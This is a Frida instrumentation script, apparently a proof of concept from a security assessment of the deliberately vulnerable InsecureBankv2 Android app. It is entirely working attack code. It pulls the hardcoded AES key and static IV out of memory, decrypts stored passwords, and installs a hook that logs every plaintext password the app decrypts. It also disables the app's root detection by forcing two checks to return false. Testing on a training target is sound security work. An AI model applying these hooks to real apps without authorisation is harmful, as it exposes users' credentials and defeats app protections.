/* Frida PoC - InsecureBankv2 runtime instrumentation */
Java.perform(function () {
    console.log("\n==================================================================");
    console.log("  FRIDA DYNAMIC INSTRUMENTATION PoC - InsecureBankv2");
    console.log("==================================================================\n");

    var Crypto = Java.use('com.android.insecurebankv2.CryptoClass');
    var inst = Crypto.$new();

    // F-01: extract hardcoded AES key from the running app memory
    console.log("[F-01] HARDCODED AES KEY extracted from memory : \"" + inst.key.value + "\"");
    var iv = inst.ivBytes.value;
    var ivhex = "";
    for (var i = 0; i < iv.length; i++) { ivhex += ("0" + (iv[i] & 0xff).toString(16)).slice(-2); }
    console.log("[F-02] STATIC IV (" + iv.length + " bytes)              : " + ivhex);

    // Prove the key works: encrypt + decrypt a sample like the app does for stored passwords
    var sample = "CustomerPass@2026";
    var enc = inst.aesEncryptedString(sample);
    console.log("\n[PoC] App-style AES encrypt(\"" + sample + "\") = " + enc.trim());
    var dec = inst.aesDeccryptedString(enc);
    console.log("[PoC] Decrypted back with the SAME hardcoded key = " + dec);
    console.log("      => Any password stored by the app is trivially recoverable (F-08).\n");

    // Hook decrypt so ANY password the app decrypts at runtime is dumped
    Crypto.aesDeccryptedString.implementation = function (s) {
        var r = this.aesDeccryptedString(s);
        console.log("[HOOK] aesDeccryptedString(ciphertext) -> PLAINTEXT PASSWORD: " + r);
        return r;
    };

    // F-15: defeat the app's root detection
    var Post = Java.use('com.android.insecurebankv2.PostLogin');
    Post.doesSUexist.implementation = function () {
        console.log("[BYPASS] PostLogin.doesSUexist() intercepted -> returning false (F-15)");
        return false;
    };
    Post.doesSuperuserApkExist.implementation = function (p) {
        console.log("[BYPASS] PostLogin.doesSuperuserApkExist() intercepted -> returning false (F-15)");
        return false;
    };

    console.log("[*] Runtime hooks installed (password-decrypt logger + root-detection bypass).");
    console.log("==================================================================\n");
});
